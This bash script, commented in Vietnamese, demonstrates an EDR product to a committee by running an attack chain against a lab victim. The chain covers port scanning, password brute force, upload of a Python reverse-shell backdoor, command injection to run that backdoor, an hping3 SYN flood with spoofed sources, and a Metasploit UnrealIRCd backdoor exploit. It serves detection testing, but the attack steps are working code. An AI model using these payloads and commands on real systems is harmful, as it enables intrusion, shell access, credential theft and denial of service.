#!/usr/bin/env bash
# ==============================================================================
# LARP EDR — kịch bản demo cho hội đồng (chạy ở MÁY TẤN CÔNG).
#
#   bash scripts/demo_committee.sh                 # chạy tuần tự, dừng chờ Enter
#   VICTIM=172.16.212.4 ATTACKER=172.16.212.3 bash scripts/demo_committee.sh  # ghi đè IP (mặc định đã là mạng lab)
#   bash scripts/demo_committee.sh 4               # bắt đầu thẳng từ Màn 4 (SYN flood)
#
# Chuỗi tấn công (đúng kịch bản): nmap dò cổng web → brute mật khẩu admin web
#   → upload backdoor.py → reverse shell (chạy file vừa upload) → hping3 SYN flood.
#
# Lab được phép: toàn bộ demo chạy trong mạng lab 172.16.212.0/24, máy nạn nhân do bạn kiểm soát.
#   - Máy nạn nhân : VICTIM_IP   (mặc định 172.16.212.4, web :5000, irc :6667; cũng là đích SYN flood)
#   - Máy tấn công : ATTACKER_IP (mặc định 172.16.212.3, listener reverse shell)
#   - Card bắn SYN : tự dò card mạng có IP thuộc 172.16.212.0/24 (ghi đè bằng SYN_IFACE)
# Mỗi màn: in mục tiêu → chờ Enter → chạy lệnh → nhắc xem gì / hỏi gì trên Dashboard.
# Dashboard: https://edr.alwayready.id.vn/   (tài khoản web nạn nhân: admin / admin123)
#
# TRƯỚC KHI DEMO SYN FLOOD: trên MÁY NẠN NHÂN chạy  sudo bash vps_up.sh --syn-demo
#   (đặt rp_filter=0 + tcp_syncookies + LARP_SYN_STATS=1 để mô hình thấy được tín hiệu),
#   và trên Dashboard bật luật 'ddos_syn_flood_ml'. Xong demo: sudo bash vps_up.sh --syn-demo-down
# ==============================================================================
set -u

# IP mạng lab (ghi đè bằng biến môi trường). Mặc định đều thuộc 172.16.212.0/24.
VICTIM_IP="${VICTIM_IP:-${VICTIM:-172.16.212.4}}"        # máy nạn nhân (đè bằng VICTIM hoặc VICTIM_IP)
ATTACKER_IP="${ATTACKER_IP:-${ATTACKER:-172.16.212.3}}"  # máy tấn công (đè bằng ATTACKER hoặc ATTACKER_IP)
VICTIM="$VICTIM_IP"; ATTACKER="$ATTACKER_IP"             # alias nội bộ — giữ nguyên thân các màn tấn công

WEB_PORT="${WEB_PORT:-5000}"
IRC_PORT="${IRC_PORT:-6667}"
RS_PORT="${RS_PORT:-4444}"
# --- SYN flood (mạng VM-to-VM, không đi qua máy Manager) ---
SYN_TARGET="${SYN_TARGET:-$VICTIM_IP}"     # đích SYN = máy nạn nhân trong mạng lab
# Giao diện bắn SYN: tự dò card mạng có IP thuộc 172.16.212.0/24 (khỏi lệ thuộc tên card).
SYN_IFACE="${SYN_IFACE:-$(ip -o -4 addr show 2>/dev/null | awk '$4 ~ /^172\.16\.212\./{split($4,a,"/"); print $2; exit}')}"
SYN_IFACE="${SYN_IFACE:-ens36}"            # fallback nếu không dò được card lab
SYN_PORT="${SYN_PORT:-$WEB_PORT}"          # cổng đích của SYN flood
SYN_SECS="${SYN_SECS:-25}"                 # thời lượng mỗi đợt
BRUTE_DELAY="${BRUTE_DELAY:-1}"            # giây giữa hai lần thử mật khẩu (brute force)
START_AT="${1:-1}"

COOKIE="$(mktemp /tmp/larp_demo_cookie.XXXX)"
PWLIST="$(mktemp /tmp/larp_demo_pw.XXXX)"
BACKDOOR="$(mktemp /tmp/larp_backdoor.XXXX.py)"
cleanup() { rm -f "$COOKIE" "$PWLIST" "$BACKDOOR" 2>/dev/null; }
trap cleanup EXIT

c_title=$'\033[1;36m'; c_cmd=$'\033[1;33m'; c_eye=$'\033[1;32m'; c_ask=$'\033[1;35m'; c_warn=$'\033[1;31m'; c_off=$'\033[0m'

have() { command -v "$1" >/dev/null 2>&1; }

banner() {  # banner SỐ "Tiêu đề"
    (( $1 < START_AT )) && return 1
    printf '\n%s══════════════════════════════════════════════════════════════%s\n' "$c_title" "$c_off"
    printf '%s  MÀN %s — %s%s\n' "$c_title" "$1" "$2" "$c_off"
    printf '%s══════════════════════════════════════════════════════════════%s\n' "$c_title" "$c_off"
    return 0
}
pause() { printf '%s  [Enter] để chạy — Ctrl+C để dừng%s ' "$c_cmd" "$c_off"; read -r _; }
run()   { printf '%s  $ %s%s\n' "$c_cmd" "$*" "$c_off"; "$@"; }
runsh() { printf '%s  $ %s%s\n' "$c_cmd" "$1" "$c_off"; bash -c "$1"; }
eye()   { printf '%s  → Trên LARP EDR: %s%s\n' "$c_eye" "$1" "$c_off"; }
ask()   { printf '%s  ❓ Hỏi AI Risk Analyst: "%s"%s\n' "$c_ask" "$1" "$c_off"; }
act()   { printf '%s  ⚡ Phản ứng: %s%s\n' "$c_ask" "$1" "$c_off"; }
need()  { have "$1" || printf '%s  (thiếu %s — cài rồi chạy lại màn này: %s)%s\n' "$c_warn" "$1" "$2" "$c_off"; }
# Kiểm cổng TCP mở trên máy đích (dùng /dev/tcp của bash, không cần cài nc).
port_open() { timeout 2 bash -c "exec 3<>/dev/tcp/$1/$2" 2>/dev/null && { exec 3>&- 3<&- 2>/dev/null; return 0; }; return 1; }

printf '%s LARP EDR DEMO — chuỗi tấn công đầy đủ %s\n' "$c_title" "$c_off"
printf '  Máy nạn nhân : %s (web :%s, irc :%s)\n' "$VICTIM_IP" "$WEB_PORT" "$IRC_PORT"
printf '  Máy tấn công : %s   (listener reverse shell :%s)\n' "$ATTACKER_IP" "$RS_PORT"
printf '  SYN flood    : %s:%s qua %s (%ss/đợt)\n' "$SYN_TARGET" "$SYN_PORT" "${SYN_IFACE:-?}" "$SYN_SECS"
printf '  Bắt đầu từ màn: %s\n' "$START_AT"

# Kiểm tra máy nạn nhân có thông không (ping một lần). Không thông -> dừng, nhắc kiểm tra.
if ! ping -c1 -W2 "$VICTIM_IP" >/dev/null 2>&1; then
    printf '%s  !! Không ping được máy nạn nhân %s — kiểm tra máy nạn nhân đã bật và cùng mạng lab 172.16.212.0/24 chưa, rồi chạy lại.%s\n' "$c_warn" "$VICTIM_IP" "$c_off"
    exit 1
fi

# ------------------------------------------------------------------------------
if banner 1 "Dò quét cổng (recon) — chứng minh bộ đọc gói TCP"; then
    eye "mở sẵn tab Sự cố để thấy sự cố 'network_service_scanning' hiện ra."
    need nmap "sudo apt install nmap"
    need curl "sudo apt install curl"
    pause

    # ---- 1.1: Port scan với TCP connect (-sT) ----
    # Khác -sS: -sT hoàn tất 3-way handshake → ESTABLISHED → agent thấy net_connection
    printf '\n  1.1 Quét cổng TCP bằng connect scan (-sT) — tạo ESTABLISHED socket thật\n'
    run sudo nmap -sT -p- -T4 --reason "$VICTIM"

    # ---- 1.2: Service version detection (-sV) ----
    # Gửi HTTP/banner probe đến port mở → Flask ghi log HTTP request
    printf '\n  1.2 Nhận diện service + version (-sV) — gửi HTTP probe vào web server\n'
    run sudo nmap -sV -sC -p "$WEB_PORT" -T4 --reason "$VICTIM"

    # ---- 1.3: HTTP request thật để tạo evidence "web request" ----
    # Flask chắc chắn log các request này → tab HTTP không còn 0
    printf '\n  1.3 Gửi HTTP request thật vào các endpoint web\n'
    for path in / /login /dashboard /api /admin; do
        code=$(curl -s -o /dev/null -w '%{http_code}' "http://$VICTIM:$WEB_PORT$path")
        printf '      GET %s → HTTP %s\n' "$path" "$code"
    done

    eye "sự cố quét cổng (~65đ); tab Bằng chứng kỹ thuật:"
    eye "  - Mục 'Network flows': danh sách cổng bị quét + trạng thái (open/closed/filtered)"
    eye "  - Mục 'HTTP': các request từ $ATTACKER đến $VICTIM:$WEB_PORT (/, /login, /dashboard...)"
    eye "  - Mục 'Network connections': ESTABLISHED socket từ $ATTACKER đến $VICTIM:$WEB_PORT"
    eye "  - Mục 'Process': không có (vì đây là scan từ ngoài, không phải process nội bộ)"

    ask "quét cổng này từ IP nào, chạm vào bao nhiêu cổng, những cổng nào mở?"
    ask "có HTTP request nào từ IP đó không, request vào những đường dẫn gì?"
    ask "đây là kiểu tấn công gì? (port scan, web recon, hay chỉ probe?)"
    ask "có những dấu hiệu, đặc trưng nào cho thấy đây là tấn công?"
    act "ở chế độ Full Auto, hệ thống tự 'Chặn IP' nguồn quét (tự gỡ sau 30 phút)."
fi

# ------------------------------------------------------------------------------
if banner 2 "Dò mật khẩu đăng nhập web (admin) — brute force"; then
    need curl "sudo apt install curl"
    # Từ điển DÀI, mật khẩu THẬT 'admin123' ở CUỐI → kẻ tấn công phải thử nhiều lần,
    # đủ thời gian để Agent phát hiện brute force và (nếu bật Full Auto) tự chặn IP
    # nguồn TRƯỚC khi dò tới mật khẩu thật. Khi IP đã bị chặn ở tường lửa máy nạn
    # nhân, các request sau không kết nối được (curl trả 000) → script DỪNG và báo
    # "không lấy được mật khẩu" để chứng minh việc chặn có hiệu lực.
    printf '%s\n' admin 123456 password root 1234 letmein qwerty abc123 test toor \
        111111 pass123 ubuntu changeme secret welcome monkey dragon master \
        p@ssw0rd admin1 adminadmin login passw0rd 12345678 iloveyou flask web123 \
        rootroot toor123 qazwsx trustno1 hunter2 superman admin123 > "$PWLIST"
    cnt=$(wc -l < "$PWLIST")
    printf '  (từ điển %s mật khẩu cho user "admin" — "admin123" (thật) ở CUỐI; %ss/lần)\n' "$cnt" "$BRUTE_DELAY"
    printf '%s  Kỳ vọng Full Auto: bị chặn IP giữa chừng → curl 000 → DỪNG, chưa tới "admin123".%s\n' "$c_eye" "$c_off"
    pause
    found=""; blocked=0; nfail=0; tried=0
    while IFS= read -r pw; do
        tried=$((tried+1))
        # --connect-timeout/--max-time: khi IP bị chặn, kết nối không thiết lập được
        # → curl in "000" và exit != 0 (không treo chờ lâu).
        code="$(curl -s -o /dev/null -w '%{http_code}' --connect-timeout 3 --max-time 6 -c "$COOKIE" \
            --data-urlencode "username=admin" --data-urlencode "password=$pw" \
            "http://$VICTIM:$WEB_PORT/login")" || code="000"
        if [[ "$code" == "000" ]]; then
            nfail=$((nfail+1))
            printf '%s  [x] admin : %-10s → KHÔNG kết nối được tới %s:%s (nghi đã bị chặn IP)%s\n' \
                "$c_warn" "$pw" "$VICTIM" "$WEB_PORT" "$c_off"
            (( nfail >= 2 )) && { blocked=1; break; }
            sleep "$BRUTE_DELAY"; continue
        fi
        loc="$(curl -s -o /dev/null -w '%{redirect_url}' --connect-timeout 3 --max-time 6 -b "$COOKIE" \
            "http://$VICTIM:$WEB_PORT/dashboard")" || loc="__CONNFAIL__"
        if [[ "$loc" == "__CONNFAIL__" ]]; then
            nfail=$((nfail+1))
            printf '%s  [x] admin : %-10s → mất kết nối khi kiểm tra đăng nhập (nghi đã bị chặn IP)%s\n' \
                "$c_warn" "$pw" "$c_off"
            (( nfail >= 2 )) && { blocked=1; break; }
            sleep "$BRUTE_DELAY"; continue
        fi
        nfail=0
        if [[ "$loc" != *"/login"* ]]; then
            printf '%s  [+] admin : %s  → ĐĂNG NHẬP THÀNH CÔNG%s\n' "$c_eye" "$pw" "$c_off"
            found="$pw"; break
        fi
        printf '  [-] admin : %-10s (thất bại, http %s)\n' "$pw" "$code"
        sleep "$BRUTE_DELAY"
    done < "$PWLIST"

    echo
    if (( blocked )); then
        printf '%s  🛑 BỊ CHẶN sau %s lần thử: LARP EDR (Full Auto) đã chặn IP %s ở tường lửa máy nạn nhân.%s\n' \
            "$c_eye" "$tried" "$ATTACKER" "$c_off"
        printf '%s     Brute force DỪNG giữa chừng — KHÔNG lấy được mật khẩu "admin123".%s\n' "$c_eye" "$c_off"
    elif [[ -n "$found" ]]; then
        printf '%s  ⚠ Dò ra mật khẩu TRƯỚC khi bị chặn. Nghĩa là Full Auto chưa bật (Settings → Auto → Save),%s\n' "$c_warn" "$c_off"
        printf '%s     hoặc chặn chậm hơn tốc độ dò — tăng BRUTE_DELAY (vd BRUTE_DELAY=2 bash %s 2) để demo rõ hơn.%s\n' "$c_warn" "$0" "$c_off"
    else
        printf '%s  (không dò ra và không bị chặn — kiểm tra web còn sống ở %s:%s không)%s\n' "$c_warn" "$VICTIM" "$WEB_PORT" "$c_off"
    fi
    eye "sự cố 'Authentication brute force' (~75đ) trên dịch vụ flask_web khi số lần thất bại vượt ngưỡng."
    eye "Full Auto BẬT: hệ thống tự 'Chặn IP' $ATTACKER (tự gỡ sau 30 phút). Full Auto TẮT: chỉ đề xuất, cần phê duyệt."
    ask "đăng nhập thất bại bao nhiêu lần, có lần nào thành công chưa?"
    ask "điểm 75 này từ đâu ra? (xem khối 'Phép tính khớp điểm' — bấm luật để nhảy tới rule thật)"
    ask "có những dấu hiệu, đặc trưng nào cho thấy đây là tấn công?"
    act "nếu chưa bật Full Auto: tab Trợ lý ứng phó AI → 'Chặn IP' nguồn $ATTACKER (cần phê duyệt)."
fi

# ------------------------------------------------------------------------------
if banner 3 "Upload backdoor.py qua web → chạy file → reverse shell (root)"; then
    need curl "sudo apt install curl"
    need nc "sudo apt install netcat-openbsd"
    printf '  3.1 Đăng nhập web bằng mật khẩu vừa dò (admin / admin123)\n'; pause
    runsh "curl -s -c '$COOKIE' --data-urlencode username=admin --data-urlencode password=admin123 http://$VICTIM:$WEB_PORT/login >/dev/null && echo 'đăng nhập OK'"

    # backdoor.py: reverse shell Python (chạy được cả python2.7 lẫn python3 trên Ubuntu 14.04).
    cat > "$BACKDOOR" <<PYEOF
import socket,os,pty
s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
s.connect(("$ATTACKER",$RS_PORT))
os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2)
pty.spawn("/bin/bash")
PYEOF

    printf '\n  3.2 Upload backdoor.py lên máy nạn nhân (lưu vào /tmp/uploads/)\n'; pause
    runsh "curl -s -b '$COOKIE' -F 'file=@$BACKDOOR;filename=backdoor.py' http://$VICTIM:$WEB_PORT/upload"
    printf '\n'
    eye "sự cố ghi 'Upload file đáng ngờ' + SHA-256 của backdoor.py (script_or_binary=true)."

    printf '\n  3.3 Mở listener rồi chèn lệnh CHẠY file vừa upload → reverse shell quay về\n'; pause
    if have nc; then
        printf '%s  Shell mở ngay dưới đây — HỘI ĐỒNG GÕ TRỰC TIẾP để kiểm chứng, ví dụ:%s\n' "$c_eye" "$c_off"
        printf '      whoami ; id ; uname -a ; hostname ; ls -la /root ; cat /etc/shadow | head\n'
        printf '%s  Gõ xong, nhấn Ctrl+C để ĐÓNG shell và sang màn tiếp theo (đừng gõ "exit").%s\n\n' "$c_warn" "$c_off"
        # Sau 2s (đợi listener bind) chèn lệnh qua /ping chạy CHÍNH file đã upload (RCE thật).
        ( sleep 2; curl -s -b "$COOKIE" --get \
            --data-urlencode "ip=127.0.0.1;python /tmp/uploads/backdoor.py || python3 /tmp/uploads/backdoor.py" \
            "http://$VICTIM:$WEB_PORT/ping" >/dev/null 2>&1 ) &
        trap 'printf "\n%s  (đã đóng shell — tiếp tục demo)%s\n" "$c_eye" "$c_off"' INT
        run nc -lvnp "$RS_PORT" || true
        trap - INT
    fi
    eye "sự cố 'Web Application Compromise' (~85đ): command injection → chạy file upload → root → kết nối ra ngoài."
    eye "tab Cây tiến trình: Flask(app.py) → sh → python(backdoor.py) → bash. Node độc hại nổi đỏ, có line nối cha→con."
    eye "tab Diễn biến: chuỗi 'Thực thi file vừa upload' + 'Kết nối điều khiển ngược' được gắn bằng chứng."
    eye "SHA-256 của backdoor.py xem ở tab Bằng chứng (chuỗi 'sha256 …') — QA không trả hash nhanh nên đừng hỏi hash khi demo."
    ask "backdoor.py được chạy từ tiến trình nào?"
    ask "có kết nối ra ngoài (reverse shell) không, tới IP:cổng nào?"
    ask "có những dấu hiệu, đặc trưng nào cho thấy đây là tấn công?"
    act "Trợ lý ứng phó AI → 'Dừng tiến trình' python backdoor.py (kiểm PID + thời điểm khởi tạo), rồi 'Chặn IP' $ATTACKER, hoặc 'Cô lập máy'."
fi

# ------------------------------------------------------------------------------
if banner 4 "SYN flood (DDoS) — phát hiện bằng mô hình Random Forest"; then
    # --- Dò hping3: PATH (command -v), /usr/sbin/hping3, /sbin/hping3 → lưu đường dẫn tuyệt đối ---
    find_hping3() {
        for c in "$(command -v hping3 2>/dev/null)" /usr/sbin/hping3 /sbin/hping3; do
            [ -n "$c" ] && [ -x "$c" ] && { printf '%s' "$c"; return 0; }
        done
        return 1
    }
    HPING3="$(find_hping3 || true)"
    # Thiếu thì thử cài ĐÚNG gói hping3 (không cài gì khác), rồi dò lại.
    if [ -z "$HPING3" ]; then
        printf '%s  hping3 chưa có — thử cài gói hping3 (sudo apt-get install -y hping3)...%s\n' "$c_warn" "$c_off"
        sudo apt-get install -y hping3 >/dev/null 2>&1 || true
        HPING3="$(find_hping3 || true)"
    fi
    if [ -z "$HPING3" ]; then
        # Cài không được (mất mạng / không quyền sudo): bỏ qua màn 4, KHÔNG dừng hẳn script.
        printf '%s  !! Không tìm/cài được hping3 (mất mạng hoặc không có quyền sudo) — BỎ QUA màn 4 SYN flood (script chạy tiếp).%s\n' "$c_warn" "$c_off"
        printf '%s     Cài thủ công rồi chạy lại riêng màn này:  sudo apt-get install -y hping3 && bash %s 4%s\n' "$c_warn" "$0" "$c_off"
    else
        printf '%s  Dùng hping3 tại: %s%s\n' "$c_eye" "$HPING3" "$c_off"
        printf '%s  Bắt buộc TRƯỚC: trên máy nạn nhân đã chạy  sudo bash vps_up.sh --syn-demo%s\n' "$c_warn" "$c_off"
        printf '%s  (đặt tcp_syncookies=0 + rp_filter=0 + LARP_SYN_STATS=1 — ĐÚNG cấu hình mô hình đã học).%s\n' "$c_warn" "$c_off"
        printf '%s  và trên Dashboard đã BẬT luật ddos_syn_flood_ml. Nếu chưa, màn này không tạo sự cố.%s\n' "$c_warn" "$c_off"
        # Tiền kiểm: SYN tới CỔNG ĐÓNG chỉ bị RST, không dồn hàng đợi -> syn_recv=0 ->
        # mô hình thấy như nền -> KHÔNG có sự cố. Cổng phải khớp cổng vps_up.sh đã chọn
        # (ghi trong /etc/larp-agent/syn_demo.port trên máy nạn nhân; mặc định 80 nếu có
        # dịch vụ ở 80, nếu không thì 5000). Đặt lại bằng:  SYN_PORT=<cổng> bash $0 4
        printf '\n  Tiền kiểm cổng đích %s:%s ...\n' "$SYN_TARGET" "$SYN_PORT"
        if port_open "$SYN_TARGET" "$SYN_PORT"; then
            eye "cổng $SYN_TARGET:$SYN_PORT ĐANG MỞ — SYN sẽ dồn hàng đợi, mô hình thấy tín hiệu."
        else
            printf '%s  !! CỔNG %s:%s ĐÓNG/không tới được. SYN tới cổng đóng = RST, syn_recv=0,%s\n' "$c_warn" "$SYN_TARGET" "$SYN_PORT" "$c_off"
            printf '%s     mô hình coi như nền -> SẼ KHÔNG tạo sự cố. Kiểm: dịch vụ nghe ở cổng này trên %s,%s\n' "$c_warn" "$SYN_TARGET" "$c_off"
            printf '%s     cổng khớp /etc/larp-agent/syn_demo.port, và chạy được hping3 qua %s. Sửa:  SYN_PORT=<cổng> bash %s 4%s\n' "$c_warn" "$SYN_IFACE" "$0" "$c_off"
        fi
        eye "mở trang chi tiết máy $VICTIM / tab Sự cố, chờ ~1 chu kỳ telemetry khi bắt đầu bắn."
        eye "THEO DÕI mô hình chấm điểm trực tiếp — trên máy chạy Manager, mở cửa sổ khác:"
        printf '%s       docker compose logs -f manager | grep synflood%s\n' "$c_eye" "$c_off"
        printf '%s     (thấy state=NORMAL->SUSPECT->DEFENDING, prob lên ~1.0, syn_recv_max tăng = tín hiệu tới).%s\n' "$c_eye" "$c_off"
        printf '  Đích: %s:%s qua %s, --rand-source (giả IP nguồn), -i u200 (~5000 gói/s), %ss.\n' "$SYN_TARGET" "$SYN_PORT" "$SYN_IFACE" "$SYN_SECS"
        printf '%s  KHÔNG dùng --flood: sẽ treo máy nạn nhân cũ. -i u200 đủ để mô hình bắt.%s\n' "$c_warn" "$c_off"
        pause
        printf '%s  Bắn %ss rồi tự dừng (Ctrl+C để dừng sớm)...%s\n' "$c_eye" "$SYN_SECS" "$c_off"
        run sudo timeout "$SYN_SECS" "$HPING3" -S -p "$SYN_PORT" --rand-source -i u200 -I "$SYN_IFACE" "$SYN_TARGET" || true
        eye "sự cố 'Ddos syn flood' (85đ, CRITICAL, bỏ qua EMA): mô hình prob≈1.0, MITRE T1499.001."
        eye "tab Phân tích AI: 9 đặc trưng cửa sổ (syn_recv_max, listen_drops_rate...) và nhãn 'tấn công'."
        ask "vì sao sự cố này là SYN flood, dựa trên đặc trưng nào?"
        ask "điểm 85 này từ đâu ra, có bỏ qua EMA không?"
        ask "có những dấu hiệu, đặc trưng nào cho thấy đây là tấn công?"
        eye "nguồn giả (hping3 --rand-source): telemetry SYN chỉ đo đặc trưng cửa sổ + syn_volume, KHÔNG lưu IP nguồn — đừng hỏi QA 'từ IP nào' (rơi xuống mô hình, chậm)."
        act "Trợ lý ứng phó AI → phê duyệt 'syn_protect' trên máy $VICTIM (bật tcp_syncookies + giới hạn tốc độ SYN, tự gỡ sau 600s)."
        act "sau khi bật syn_protect: bắn lại đợt nữa để cho hội đồng thấy số gói lọt vào giảm hẳn."
    fi
fi

# ------------------------------------------------------------------------------
if banner 5 "Dịch vụ mạng sinh shell — UnrealIRCd 3.2.8.1 backdoor (KB2)"; then
    need msfconsole "sudo apt install metasploit-framework"
    eye "trước khi chạy: trang Rules → mở rule 'Webshell Detection on Linux' (shell-from-network-daemon-parent)."
    eye "muốn tạo sự cố thật thì bấm 'Kích hoạt' rule đó rồi mới chạy lệnh dưới."
    pause
    if have msfconsole; then
        run msfconsole -q -x "use exploit/unix/irc/unreal_ircd_3281_backdoor; set RHOSTS $VICTIM; set RPORT $IRC_PORT; set PAYLOAD cmd/unix/reverse_perl; set LHOST $ATTACKER; set LPORT 4445; run; sleep 3; sessions -C id; sessions -C 'whoami; uname -a'; exit -y"
    fi
    eye "rule khớp shell do ircd sinh ra (ParentImage endswith /ircd — sống <1s vẫn bắt được vì chạy trên sự kiện exec)."
    ask "tiến trình nào sinh ra shell, tiến trình cha là gì?"
    ask "có kết nối ra ngoài không, tới IP:cổng nào?"
    ask "có những dấu hiệu, đặc trưng nào cho thấy đây là tấn công?"
    eye "mở Rule Assistant: sinh lại rule này từ mô tả tiếng Việt → validator đạt + dry-run 24h ra số lần khớp thật."
fi

# ------------------------------------------------------------------------------
if banner 6 "Quét lỗ hổng CVE (thao tác trên Dashboard, không cần lệnh)"; then
    eye "trang Threat Intelligence / CVE → 'Thu thập inventory' → 'Kiểm tra lỗ hổng ngay'."
    eye "chỉ ra proftpd 1.3.5 và unrealircd 3.2.8.1 (có bằng chứng file) — đúng hai dịch vụ vừa khai thác."
    pause
    printf '  (không có lệnh ở máy tấn công cho màn này)\n'
fi

# ------------------------------------------------------------------------------
printf '\n%s HẾT DEMO %s\n' "$c_title" "$c_off"
printf '  Trả máy nạn nhân về trạng thái cũ (chạy TRÊN máy nạn nhân):\n'
printf '    sudo bash vps_up.sh --syn-demo-down          # trả rp_filter + tcp_syncookies, gỡ chain SYN\n'
printf '    iptables-restore < /etc/larp-agent/iptables.before-open.v4   # nếu đã mở tường lửa demo\n'
